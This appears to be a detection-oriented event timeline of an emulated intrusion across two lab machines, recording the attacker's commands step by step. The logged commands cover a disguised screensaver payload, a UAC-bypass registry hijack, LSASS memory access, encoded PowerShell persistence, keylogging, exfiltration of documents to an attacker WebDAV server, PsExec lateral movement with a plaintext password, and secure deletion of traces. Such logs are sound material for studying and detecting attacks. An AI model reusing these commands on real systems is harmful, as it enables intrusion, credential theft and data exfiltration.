196,081 events in the logs, 71 programs of the break-in, 201 lines. Times are UTC.

| Time | Machine | Program | What | Detail |
|---|---|---|---|---|
| 02:55:56 | SCRANTON | â€®cod.3aka3.scr | start | `"C:\ProgramData\victim\â€®cod.3aka3.scr" /S (the start)` |
| 02:55:59 | SCRANTON | â€®cod.3aka3.scr | connects to | `192[.]168[.]0[.]5:1234` |
| 02:56:04 | SCRANTON | cmd.exe | start | `"C:\windows\system32\cmd.exe" (started by â€®cod.3aka3.scr)` |
| 02:56:14 | SCRANTON | powershell.exe | start | `powershell (started by cmd.exe)` |
| 02:56:17 | SCRANTON | powershell.exe | script | `$env:APPDATA;$files=ChildItem -Path $env:USERPROFILE\ -Include *.doc,*.xps,*.xls,*.ppt,*.pps,*.wps,*.wpd,*.ods,*.odt,*.lwp,*.jtd,*...` |
| 02:56:18 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Roaming\Draft.Zip` |
| 02:57:00 | SCRANTON | â€®cod.3aka3.scr | writes | `C:\Users\pbeesly\Downloads\monkey.png` |
| 02:57:12 | SCRANTON | cmd.exe | start | `"C:\windows\system32\cmd.exe" (started by â€®cod.3aka3.scr)` |
| 02:57:15 | SCRANTON | powershell.exe | start | `powershell (started by cmd.exe)` |
| 02:57:18 | SCRANTON | powershell.exe | script | `New-Item -Path HKCU:\Software\Classes -Name Folder -Force;` |
| 02:57:18 | SCRANTON | powershell.exe | script | `New-Item -Path HKCU:\Software\Classes\Folder -Name shell -Force;` |
| 02:57:18 | SCRANTON | powershell.exe | script | `New-Item -Path HKCU:\Software\Classes\Folder\shell -Name open -Force;` |
| 02:57:18 | SCRANTON | powershell.exe | script | `New-Item -Path HKCU:\Software\Classes\Folder\shell\open -Name command -Force;` |
| 02:58:07 | SCRANTON | powershell.exe | script | `Set-ItemProperty -Path "HKCU:\Software\Classes\Folder\shell\open\command" -Name "(Default)"` |
| 02:58:18 | SCRANTON | powershell.exe | registry | `HKU\S-1-5-21-1830255721-3727074217-2423397540-1107_Classes\Folder\shell\open\command\(Default) = powershell.exe -noni -noexit -ep ...` |
| 02:58:28 | SCRANTON | powershell.exe | script | `Set-ItemProperty -Path "HKCU:\Software\Classes\Folder\shell\open\command" -Name "DelegateExecute" -Force` |
| 02:58:30 | SCRANTON | powershell.exe | registry | `HKU\S-1-5-21-1830255721-3727074217-2423397540-1107_Classes\Folder\shell\open\command\DelegateExecute = (Empty)` |
| 02:58:42 | SCRANTON | sdclt.exe | start | `C:\windows\system32\sdclt.exe (started by cmd.exe)` |
| 02:58:42 | SCRANTON | sdclt.exe | start | `"C:\windows\system32\sdclt.exe" (started by cmd.exe)` |
| 02:58:43 | SCRANTON | sdclt.exe | start | `"C:\windows\system32\sdclt.exe" (started by cmd.exe)` |
| 02:58:43 | SCRANTON | control.exe | start | `"C:\Windows\System32\control.exe" /name Microsoft.BackupAndRestoreCenter (started by sdclt.exe)` |
| 02:58:44 | SCRANTON | powershell.exe | start | `"PowerShell.exe" -noni -noexit -ep bypass -window hidden -c "sal a New-Object;Add-Type -AssemblyName 'System.Drawing'; $g=a System... (started by control.exe)` |
| 02:58:45 | SCRANTON | powershell.exe | script | `$cFIrwwpZzGzU = @" [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllo...` |
| 02:58:45 | SCRANTON | powershell.exe | script | `sal a New-Object;Add-Type -AssemblyName 'System.Drawing'; $g=a System.Drawing.Bitmap('C:\Users\pbeesly\Downloads\monkey.png');$o=a...` |
| 02:58:45 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\qkbkqqbs` |
| 02:58:45 | SCRANTON | csc.exe | start | `"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\pbeesly\AppData\Local\Temp\qkbkqqbs\qkbk... (started by powershell.exe)` |
| 02:58:45 | SCRANTON | cvtres.exe | start | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\pbeesly\AppData\Local\Te... (started by csc.exe)` |
| 02:58:45 | SCRANTON | powershell.exe | connects to | `192[.]168[.]0[.]5:443` |
| 02:59:04 | SCRANTON | powershell.exe | start | `powershell (started by cmd.exe)` |
| 02:59:15 | SCRANTON | powershell.exe | script | `Remove-Item -Path HKCU:\Software\Classes\Folder* -Recurse -Force` |
| 02:59:42 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Downloads\SysinternalsSuite.zip` |
| 03:00:13 | SCRANTON | powershell.exe | start | `powershell.exe (started by powershell.exe)` |
| 03:00:25 | SCRANTON | powershell.exe | script | `Expand-Archive -LiteralPath "$env:USERPROFILE\Downloads\SysinternalsSuite.zip" -DestinationPath "$env:USERPROFILE\Downloads\"` |
| 03:00:25 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Downloads\SysinternalsSuite` |
| 03:00:25 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Downloads\SysinternalsSuite\psping.exe (and 152 more in this folder)` |
| 03:00:38 | SCRANTON | powershell.exe | script | `if (-Not (Test-Path -Path "C:\Program Files\SysinternalsSuite")) { Move-Item -Path $env:USERPROFILE\Downloads\SysinternalsSuite -D...` |
| 03:01:03 | SCRANTON | powershell.exe | script | `get-process` |
| 03:01:03 | SCRANTON | powershell.exe | opens memory of | `lsass.exe, rights 0x1000` |
| 03:01:27 | SCRANTON | powershell.exe | script | `stop-process -id 8524 -Force` |
| 03:01:51 | SCRANTON | powershell.exe | script | `gci C:\programdata\victim\` |
| 03:02:04 | SCRANTON | powershell.exe | script | `.\sdelete64.exe /accepteula "C:\programdata\victim\???cod.3aka3.scr"` |
| 03:02:04 | SCRANTON | sdelete64.exe | start | `"C:\Program Files\SysinternalsSuite\sdelete64.exe" /accepteula C:\programdata\victim\???cod.3aka3.scr (started by powershell.exe)` |
| 03:03:14 | SCRANTON | powershell.exe | script | `.\sdelete64.exe /accepteula "$env:APPDATA\Draft.Zip"` |
| 03:03:14 | SCRANTON | sdelete64.exe | start | `"C:\Program Files\SysinternalsSuite\sdelete64.exe" /accepteula C:\Users\pbeesly\AppData\Roaming\Draft.Zip (started by powershell.exe)` |
| 03:03:33 | SCRANTON | powershell.exe | script | `.\sdelete64.exe /accepteula "$env:USERPROFILE\Downloads\SysinternalsSuite.zip"` |
| 03:03:33 | SCRANTON | sdelete64.exe | start | `"C:\Program Files\SysinternalsSuite\sdelete64.exe" /accepteula C:\Users\pbeesly\Downloads\SysinternalsSuite.zip (started by powershell.exe)` |
| 03:03:49 | SCRANTON | powershell.exe | script | `Move-Item .\readme.txt readme.ps1` |
| 03:03:57 | SCRANTON | powershell.exe | script | `. .\readme.ps1` |
| 03:04:03 | SCRANTON | powershell.exe | script | `Invoke-Discovery` |
| 03:04:03 | SCRANTON | powershell.exe | script | `defines Invoke-Discovery` |
| 03:04:04 | SCRANTON | powershell.exe | script | `defines Get-AttributesMask` |
| 03:04:15 | SCRANTON | powershell.exe | script | `Invoke-Persistence -PersistStep 1` |
| 03:04:15 | SCRANTON | services.exe | new service | `Java(TM) Virtual Machine Support Service: C:\Windows\System32\javamtsup.exe` |
| 03:04:23 | SCRANTON | powershell.exe | script | `Invoke-Persistence -PersistStep 2` |
| 03:04:23 | SCRANTON | powershell.exe | registry | `HKLM\SOFTWARE\Javasoft\value Supplement = powershell.exe -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcgBdADoAOgBTAGkAegBlACAALQBlAHE...` |
| 03:04:23 | SCRANTON | powershell.exe | writes | `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\hostui.lnk` |
| 03:04:34 | SCRANTON | powershell.exe | script | `& "C:\Program Files\SysinternalsSuite\accesschk.exe"` |
| 03:04:34 | SCRANTON | accessChk.exe | start | `"C:\Program Files\SysinternalsSuite\accesschk.exe" (started by powershell.exe)` |
| 03:04:35 | SCRANTON | accessChk.exe | writes | `C:\Program Files\SysinternalsSuite\passwordsDB` |
| 03:04:56 | SCRANTON | powershell.exe | script | `Get-PrivateKeys` |
| 03:04:56 | SCRANTON | powershell.exe | script | `defines Get-PrivateKeys` |
| 03:04:57 | SCRANTON | powershell.exe | registry | `HKLM\SOFTWARE\Microsoft\SystemCertificates\Remote Desktop\Certificates\615B93C2D2B647D1670500B3338EAAEC83BA5646\Blob = Binary Data` |
| 03:04:57 | SCRANTON | powershell.exe | registry | `HKLM\SOFTWARE\Microsoft\SystemCertificates\MY\Certificates\48B5E43D09D080DF8863152FD22ED7C43443D499\Blob = Binary Data` |
| 03:04:57 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Downloads\coyn5igj.3io.pfx` |
| 03:05:16 | SCRANTON | powershell.exe | injects into | `lsass.exe` |
| 03:05:16 | SCRANTON | powershell.exe | opens memory of | `lsass.exe, rights 0x1f3fff` |
| 03:05:16 | SCRANTON | powershell.exe | opens memory of | `lsass.exe, rights 0x1fffff` |
| 03:05:24 | SCRANTON | powershell.exe | start | `powershell.exe (started by powershell.exe)` |
| 03:05:38 | SCRANTON | powershell.exe | script | `Move-Item .\psversion.txt psversion.ps1` |
| 03:05:45 | SCRANTON | powershell.exe | script | `. .\psversion.ps1` |
| 03:05:53 | SCRANTON | powershell.exe | script | `Invoke-ScreenCapture;Start-Sleep -Seconds 3;View-Job -JobName "Screenshot"` |
| 03:05:53 | SCRANTON | powershell.exe | script | `defines Invoke-ScreenCapture` |
| 03:05:56 | SCRANTON | powershell.exe | start | `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -Version 5.1 -s -NoLogo -NoProfile (started by powershell.exe)` |
| 03:05:59 | SCRANTON | powershell.exe | script | `Write-Host "nJobPIDn------n$PID" while($true){ $RandomFileName = [System.IO.Path]::GetRandomFileName(); $Filepath="$env:USERPRO...` |
| 03:06:00 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Downloads\gwq4xdwv.s5g.bmp` |
| 03:06:01 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\Windows\PowerShell\ScheduledJobs` |
| 03:06:42 | SCRANTON | powershell.exe | script | `Get-Clipboard` |
| 03:06:47 | SCRANTON | powershell.exe | script | `Keystroke-Check` |
| 03:06:47 | SCRANTON | powershell.exe | script | `defines Keystroke-Check` |
| 03:06:59 | SCRANTON | powershell.exe | script | `Get-Keystrokes;Start-Sleep -Seconds 15;View-Job -JobName "Keystrokes"` |
| 03:06:59 | SCRANTON | powershell.exe | script | `defines Get-Keystrokes` |
| 03:06:59 | SCRANTON | powershell.exe | start | `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -Version 5.1 -s -NoLogo -NoProfile (started by powershell.exe)` |
| 03:07:01 | SCRANTON | powershell.exe | script | `Write-Host "nJobPIDn------n$PID" [Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms') \| Out-Null try { $ImportDll...` |
| 03:07:36 | SCRANTON | powershell.exe | script | `View-Job -JobName "Keystrokes"` |
| 03:07:49 | SCRANTON | powershell.exe | script | `Remove-Job -Name "Keystrokes" -Force` |
| 03:07:54 | SCRANTON | powershell.exe | script | `Remove-Job -Name "Screenshot" -Force` |
| 03:08:02 | SCRANTON | powershell.exe | script | `Invoke-Exfil` |
| 03:08:02 | SCRANTON | powershell.exe | script | `defines Invoke-Exfil` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\0piklvia (and 1 more in this folder)` |
| 03:08:03 | SCRANTON | csc.exe | start | `"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\pbeesly\AppData\Local\Temp\0piklvia\0pik... (started by powershell.exe)` |
| 03:08:03 | SCRANTON | cvtres.exe | start | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\pbeesly\AppData\Local\Te... (started by csc.exe)` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Program Files\WindowsPowerShell\Scripts` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Program Files\WindowsPowerShell\Scripts\InstalledScriptInfos` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Documents\WindowsPowerShell` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Documents\WindowsPowerShell\Scripts` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\Documents\WindowsPowerShell\Scripts\InstalledScriptInfos` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Program Files\PackageManagement` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Program Files\PackageManagement\ProviderAssemblies` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\PackageManagement` |
| 03:08:03 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\PackageManagement\ProviderAssemblies` |
| 03:08:04 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\Microsoft.PackageManagement\mvgzaomk.ypp (and 3 more in this folder)` |
| 03:08:04 | SCRANTON | powershell.exe | connects to | `23[.]4[.]15[.]75:443` |
| 03:08:04 | SCRANTON | powershell.exe | connects to | `72[.]21[.]81[.]200:443` |
| 03:08:04 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\AppData\Local\Temp\Microsoft.PackageManagement\mvgzaomk.ypp (and 3 more in this folder)` |
| 03:08:25 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\Microsoft.PackageManagement\vwdzuwxb.umw (and 17 more in this folder)` |
| 03:08:25 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\AppData\Local\Temp\Microsoft.PackageManagement\vwdzuwxb.umw (and 17 more in this folder)` |
| 03:08:25 | SCRANTON | powershell.exe | writes | `C:\Program Files\PackageManagement\ProviderAssemblies\nuget` |
| 03:08:25 | SCRANTON | powershell.exe | writes | `C:\Program Files\PackageManagement\ProviderAssemblies\nuget\2[.]8[.]5[.]208` |
| 03:08:25 | SCRANTON | powershell.exe | writes | `C:\Program Files\PackageManagement\ProviderAssemblies\nuget\2[.]8[.]5[.]208\Microsoft.PackageManagement.NuGetProvider.dll` |
| 03:08:30 | SCRANTON | powershell.exe | connects to | `168[.]61[.]186[.]235:443` |
| 03:08:30 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\Windows\PowerShell\PowerShellGet` |
| 03:08:30 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\Windows\PowerShell\PowerShellGet\PSRepositories.xml` |
| 03:08:31 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Roaming\NuGet (and 1 more in this folder)` |
| 03:08:31 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Roaming\NuGet\nuget.config` |
| 03:08:32 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\1012367794 (and 2 more in this folder)` |
| 03:08:33 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\1012367794\7Zip4Powershell` |
| 03:08:33 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\1012367794\7Zip4Powershell\7Zip4Powershell.nupkg (and 8 more in this folder)` |
| 03:08:33 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\AppData\Local\Temp\1012367794\7Zip4Powershell\7Zip4Powershell.nuspec (and 8 more in this folder)` |
| 03:08:33 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\AppData\Local\Temp\istn50ud.nupkg` |
| 03:08:34 | SCRANTON | powershell.exe | writes | `C:\Program Files\WindowsPowerShell\Modules\7Zip4Powershell` |
| 03:08:34 | SCRANTON | powershell.exe | writes | `C:\Program Files\WindowsPowerShell\Modules\7Zip4Powershell\1[.]10[.]0[.]0` |
| 03:08:34 | SCRANTON | powershell.exe | writes | `C:\Program Files\WindowsPowerShell\Modules\7Zip4Powershell\1[.]10[.]0[.]0\7z.dll (and 7 more in this folder)` |
| 03:08:47 | SCRANTON | powershell.exe | connects to | `192[.]168[.]0[.]4:80` |
| 03:08:50 | SCRANTON | rundll32.exe | start | `rundll32.exe C:\windows\system32\davclnt.dll,DavSetCookie 192[.]168[.]0[.]4 http://192[.]168[.]0[.]4/webdav (names 192[.]168[.]0[.]4, a server of the break-in)` |
| 03:08:50 | SCRANTON | rundll32.exe | start | `rundll32.exe C:\windows\system32\davclnt.dll,DavSetCookie 192[.]168[.]0[.]4 http://192[.]168[.]0[.]4/webdav (names 192[.]168[.]0[.]4, a server of the break-in)` |
| 03:08:51 | SCRANTON | powershell.exe | script | `defines Invoke-BeachCleanup` |
| 03:08:51 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\Downloads\coyn5igj.3io.pfx (and 2 more in this folder)` |
| 03:08:51 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\AppData\Roaming\OfficeSupplies.7z` |
| 03:09:04 | SCRANTON | powershell.exe | script | `Ad-Search Computer Name *` |
| 03:09:04 | SCRANTON | powershell.exe | connects to | `10[.]0[.]0[.]4:389 NEWYORK` |
| 03:09:04 | SCRANTON | powershell.exe | deletes | `C:\Users\pbeesly\AppData\Local\Microsoft\Windows\SchCache\dmevals.local.sch` |
| 03:09:04 | SCRANTON | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\Windows\SchCache\dmevals.local.sch` |
| 03:09:04 | SCRANTON | powershell.exe | registry | `HKU\S-1-5-21-1830255721-3727074217-2423397540-1107\Software\Microsoft\ADs\Providers\LDAP\CN=Aggregate,CN=Schema,CN=Configuration,D...` |
| 03:09:04 | SCRANTON | powershell.exe | registry | `HKU\S-1-5-21-1830255721-3727074217-2423397540-1107\Software\Microsoft\ADs\Providers\LDAP\CN=Aggregate,CN=Schema,CN=Configuration,D...` |
| 03:09:23 | SCRANTON | powershell.exe | script | `Invoke-Command -ComputerName NASHUA -ScriptBlock { Get-Process -IncludeUserName \| Select-Object UserName,SessionId \| Where-Object ...` |
| 03:09:23 | SCRANTON | powershell.exe | connects to | `10[.]0[.]1[.]6:5985 NASHUA` |
| 03:09:23 | NASHUA | wsmprovhost.exe | start | `C:\windows\system32\wsmprovhost.exe -Embedding (PowerShell from another machine)` |
| 03:09:28 | NASHUA | wsmprovhost.exe | script | `Get-Process -IncludeUserName \| Select-Object UserName,SessionId \| Where-Object { $_.UserName -like "*\$env:USERNAME" } \| Sort-Object SessionId -Unique` |
| 03:09:29 | NASHUA | wsmprovhost.exe | opens memory of | `lsass.exe, rights 0x1f3fff` |
| 03:09:29 | NASHUA | wsmprovhost.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\CLR_v4.0` |
| 03:09:29 | NASHUA | wsmprovhost.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\CLR_v4.0\UsageLogs` |
| 03:09:29 | NASHUA | wsmprovhost.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\CLR_v4.0\UsageLogs\wsmprovhost.exe.log` |
| 03:10:22 | SCRANTON | powershell.exe | script | `Invoke-SeaDukeStage -ComputerName NASHUA` |
| 03:10:22 | SCRANTON | rundll32.exe | start | `rundll32.exe C:\windows\system32\davclnt.dll,DavSetCookie 192[.]168[.]0[.]4 http://192[.]168[.]0[.]4/webdav (names 192[.]168[.]0[.]4, a server of the break-in)` |
| 03:10:23 | SCRANTON | rundll32.exe | start | `rundll32.exe C:\windows\system32\davclnt.dll,DavSetCookie 192[.]168[.]0[.]4 http://192[.]168[.]0[.]4/webdav (names 192[.]168[.]0[.]4, a server of the break-in)` |
| 03:10:23 | SCRANTON | rundll32.exe | start | `rundll32.exe C:\windows\system32\davclnt.dll,DavSetCookie 192[.]168[.]0[.]4 http://192[.]168[.]0[.]4/webdav (names 192[.]168[.]0[.]4, a server of the break-in)` |
| 03:11:18 | SCRANTON | powershell.exe | script | `.\PsExec64.exe -accepteula \\NASHUA -u "dmevals\pbeesly" -p "Fl0nk3rt0n!T0by" -i 2 "C:\Windows\Temp\python.exe"` |
| 03:11:18 | SCRANTON | PsExec64.exe | start | `"C:\Program Files\SysinternalsSuite\PsExec64.exe" -accepteula \\NASHUA -u dmevals\pbeesly -p Fl0nk3rt0n!T0by -i 2 C:\Windows\Temp\python.exe (started by powershell.exe)` |
| 03:11:18 | SCRANTON | PsExec64.exe | connects to | `10[.]0[.]1[.]6:135 NASHUA` |
| 03:11:39 | NASHUA | services.exe | new service | `PSEXESVC: %SystemRoot%\PSEXESVC.exe` |
| 03:11:39 | NASHUA | PSEXESVC.exe | start | `C:\windows\PSEXESVC.exe (PsExec from another machine)` |
| 03:11:40 | NASHUA | python.exe | start | `"C:\Windows\Temp\python.exe" (started by PSEXESVC.exe)` |
| 03:12:25 | SCRANTON | PsExec64.exe | start | `"C:\Program Files\SysinternalsSuite\PsExec64.exe" -accepteula \\NASHUA -u dmevals\pbeesly -p Fl0nk3rt0n!T0by -i 2 C:\Windows\Temp\python.exe (started by powershell.exe)` |
| 03:12:25 | SCRANTON | PsExec64.exe | connects to | `10[.]0[.]1[.]6:135 NASHUA` |
| 03:12:46 | NASHUA | services.exe | new service | `PSEXESVC: %SystemRoot%\PSEXESVC.exe` |
| 03:12:46 | NASHUA | PSEXESVC.exe | start | `C:\windows\PSEXESVC.exe (PsExec from another machine)` |
| 03:12:46 | NASHUA | python.exe | start | `"C:\Windows\Temp\python.exe" (started by PSEXESVC.exe)` |
| 03:13:28 | SCRANTON | PsExec64.exe | start | `"C:\Program Files\SysinternalsSuite\PsExec64.exe" -accepteula \\NASHUA -u dmevals\pbeesly -p Fl0nk3rt0n!T0by -i 2 C:\Windows\Temp\python.exe (started by powershell.exe)` |
| 03:13:28 | SCRANTON | PsExec64.exe | connects to | `10[.]0[.]1[.]6:135 NASHUA` |
| 03:13:49 | NASHUA | services.exe | new service | `PSEXESVC: %SystemRoot%\PSEXESVC.exe` |
| 03:13:49 | NASHUA | PSEXESVC.exe | start | `C:\windows\PSEXESVC.exe (PsExec from another machine)` |
| 03:13:49 | NASHUA | python.exe | start | `"C:\Windows\Temp\python.exe" (started by PSEXESVC.exe)` |
| 03:14:42 | SCRANTON | PsExec64.exe | start | `"C:\Program Files\SysinternalsSuite\PsExec64.exe" -accepteula \\NASHUA -u dmevals\pbeesly -p Fl0nk3rt0n!T0by -i 2 C:\Windows\Temp\python.exe (started by powershell.exe)` |
| 03:14:42 | SCRANTON | PsExec64.exe | connects to | `10[.]0[.]1[.]6:135 NASHUA` |
| 03:15:03 | NASHUA | services.exe | new service | `PSEXESVC: %SystemRoot%\PSEXESVC.exe` |
| 03:15:03 | NASHUA | PSEXESVC.exe | start | `C:\windows\PSEXESVC.exe (PsExec from another machine)` |
| 03:15:03 | NASHUA | python.exe | start | `"C:\Windows\Temp\python.exe" (started by PSEXESVC.exe)` |
| 03:15:04 | NASHUA | python.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\_MEI29522` |
| 03:15:04 | NASHUA | python.exe | writes | `C:\Users\pbeesly\AppData\Local\Temp\_MEI29522\Microsoft.VC90.CRT.manifest (and 15 more in this folder)` |
| 03:15:04 | NASHUA | python.exe | start | `"C:\Windows\Temp\python.exe" (started by python.exe)` |
| 03:15:05 | NASHUA | python.exe | connects to | `192[.]168[.]0[.]4:8443` |
| 03:15:31 | NASHUA | python.exe | writes | `C:\Windows\Temp\Rar.exe (and 1 more in this folder)` |
| 03:15:48 | NASHUA | powershell.exe | start | `powershell.exe (started by python.exe)` |
| 03:15:48 | NASHUA | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\Windows\PowerShell` |
| 03:15:59 | NASHUA | powershell.exe | script | `$env:APPDATA;$files=ChildItem -Path $env:USERPROFILE\ -Include *.doc,*.xps,*.xls,*.ppt,*.pps,*.wps,*.wpd,*.ods,*.odt,*.lwp,*.jtd,*...` |
| 03:16:00 | NASHUA | powershell.exe | writes | `C:\Users\pbeesly\AppData\Roaming\working.zip` |
| 03:16:19 | NASHUA | powershell.exe | script | `.\Rar.exe a -hpfGzq5yKw "$env:USERPROFILE\Desktop\working.zip" "$env:APPDATA\working.zip"` |
| 03:16:19 | NASHUA | Rar.exe | start | `"C:\Windows\Temp\Rar.exe" a -hpfGzq5yKw C:\Users\pbeesly\Desktop\working.zip C:\Users\pbeesly\AppData\Roaming\working.zip (started by powershell.exe)` |
| 03:16:19 | NASHUA | Rar.exe | writes | `C:\Users\pbeesly\Desktop\working.zip` |
| 03:16:28 | NASHUA | powershell.exe | writes | `C:\Users\pbeesly\AppData\Local\Microsoft\CLR_v4.0\UsageLogs\powershell.exe.log` |
| 03:16:40 | NASHUA | cmd.exe | start | `C:\windows\system32\cmd.exe (started by python.exe)` |
| 03:16:52 | NASHUA | sdelete64.exe | start | `.\sdelete64.exe /accepteula "C:\Windows\Temp\Rar.exe" (started by cmd.exe)` |
| 03:16:52 | NASHUA | sdelete64.exe | deletes | `C:\Windows\Temp\Rar.exe` |
| 03:17:18 | NASHUA | sdelete64.exe | start | `.\sdelete64.exe /accepteula "C:\Users\pbeesly\AppData\Roaming\working.zip" (started by cmd.exe)` |
| 03:17:41 | NASHUA | sdelete64.exe | start | `.\sdelete64.exe /accepteula "C:\Users\pbeesly\Desktop\working.zip" (started by cmd.exe)` |
| 03:17:41 | NASHUA | sdelete64.exe | deletes | `C:\Users\pbeesly\Desktop\working.zip` |
| 03:17:52 | NASHUA | cmd.exe | deletes | `C:\Windows\Temp\sdelete64.exe` |
| 03:17:59 | NASHUA | python.exe | deletes | `C:\Users\pbeesly\AppData\Local\Temp\_MEI29522\bz2.pyd (and 15 more in this folder)` |
| 03:19:14 | SCRANTON | javamtsup.exe | start | `C:\Windows\System32\javamtsup.exe (uses javamtsup, written by the break-in)` |
| 03:19:14 | SCRANTON | rundll32.exe | start | `rundll32.exe (started by javamtsup.exe)` |
| 03:21:19 | SCRANTON | cmd.exe | start | `C:\windows\system32\cmd.exe /c ""C:\Windows\System32\hostui.bat" " (uses hostui, written by the break-in)` |
| 03:21:19 | SCRANTON | powershell.exe | start | `powershell.exe -c "Start-Process C:\Windows\System32\hostui.exe -verb runas" (started by cmd.exe)` |
| 03:21:26 | SCRANTON | powershell.exe | script | `Start-Process C:\Windows\System32\hostui.exe -verb runas` |
| 03:21:27 | SCRANTON | hostui.exe | start | `"C:\Windows\System32\hostui.exe" (started by powershell.exe)` |
| 03:21:27 | SCRANTON | powershell.exe | start | `powershell.exe -c "Get-ItemPropertyValue 'HKLM:\\SOFTWARE\Javasoft' 'value Supplement' \| Invoke-Expression" (started by hostui.exe)` |
| 03:21:28 | SCRANTON | powershell.exe | script | `Get-ItemPropertyValue 'HKLM:\\SOFTWARE\Javasoft' 'value Supplement' \| Invoke-Expression` |
| 03:21:28 | SCRANTON | powershell.exe | script | `powershell.exe -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcgBdADoAOgBTAGkAegBlACAALQBlAHEAIAA0ACkAewAkAGIAPQAkAGUAbgB2ADoAdwBpAG4AZ...` |
| 03:21:28 | SCRANTON | powershell.exe | start | `"C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcgBdADoAOgBTAGkAegBlACAALQBl... (started by powershell.exe)` |
| 03:21:29 | SCRANTON | powershell.exe | script | `if([IntPtr]::Size -eq 4){$b=$env:windir+'\sysnative\WindowsPowerShell\v1.0\powershell.exe'}else{$b='powershell.exe'};$s=New-Object...` |
| 03:21:29 | SCRANTON | powershell.exe | start | `"powershell.exe" -nop -w hidden -c &([scriptblock]::create((New-Object System.IO.StreamReader(New-Object System.IO.Compression.Gzi... (started by powershell.exe)` |
| 03:21:30 | SCRANTON | powershell.exe | connects to | `192[.]168[.]0[.]4:443` |
